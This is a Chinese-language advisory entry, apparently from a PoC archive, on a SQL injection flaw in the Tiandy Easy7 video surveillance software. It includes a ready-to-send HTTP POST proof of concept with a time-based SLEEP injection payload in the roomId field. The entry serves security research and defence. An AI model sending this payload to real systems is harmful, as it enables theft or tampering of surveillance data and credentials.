---
title: 天地伟业Easy7 /Easy7/rest/inquestRoom/getInquestRoomChannelInfo SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-05-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/9ZdU5c6dqH6RGBztDvejmjx5jBWbmcHDrzuoI8D5LikV6hBHRiwJ_ymz6uN-dVP2dSvxuILLyH2i3VOxi3mCOsBCC7hCRDTZAdfGpm-XVRKfVPPXmiOlaZnISJ_A9yLjFw
references:
- https://mrxn.net/jswz/1422.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5
- https://www.ddpoc.com/DVB-2024-6549.html
---

# 天地伟业Easy7 /Easy7/rest/inquestRoom/getInquestRoomChannelInfo SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9ZdU5c6dqH6RGBztDvejmjx5jBWbmcHDrzuoI8D5LikV6hBHRiwJ_ymz6uN-dVP2dSvxuILLyH2i3VOxi3mCOsBCC7hCRDTZAdfGpm-XVRKfVPPXmiOlaZnISJ_A9yLjFw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

天地伟业Easy7是一款视频监控管理软件系统。其/Easy7/rest/inquestRoom/getInquestRoomChannelInfo接口因未对用户输入进行充分过滤，存在SQL注入漏洞。攻击者可通过构造恶意请求执行任意SQL语句，可能导致数据库中的敏感信息（如监控配置、用户凭证等）被窃取，或对数据库进行非法篡改，进而影响视频监控系统的正常运行和数据完整性。

## PoC

```http
POST /Easy7/rest/inquestRoom/getInquestRoomChannelInfo HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 62
User-Agent: Mozilla/5.0 (Windows NT 5.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/35.0.2309.372 Safari/537.36
Connection: close
Accept-Encoding: gzip

roomId=' AND (SELECT 4741 FROM (SELECT(SLEEP(4)))SmPB)-- OuaM
```

独立文件：[`pocs/2026/2026_天地伟业easy7-easy7-rest-inquestroom-getinquestroomchannelinfo-sql-注入漏洞.http`](../../pocs/2026/2026_天地伟业easy7-easy7-rest-inquestroom-getinquestroomchannelinfo-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/1422.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://mrxn.net/tag/SQL%E6%B3%A8%E5%85%A5
- https://www.ddpoc.com/DVB-2024-6549.html
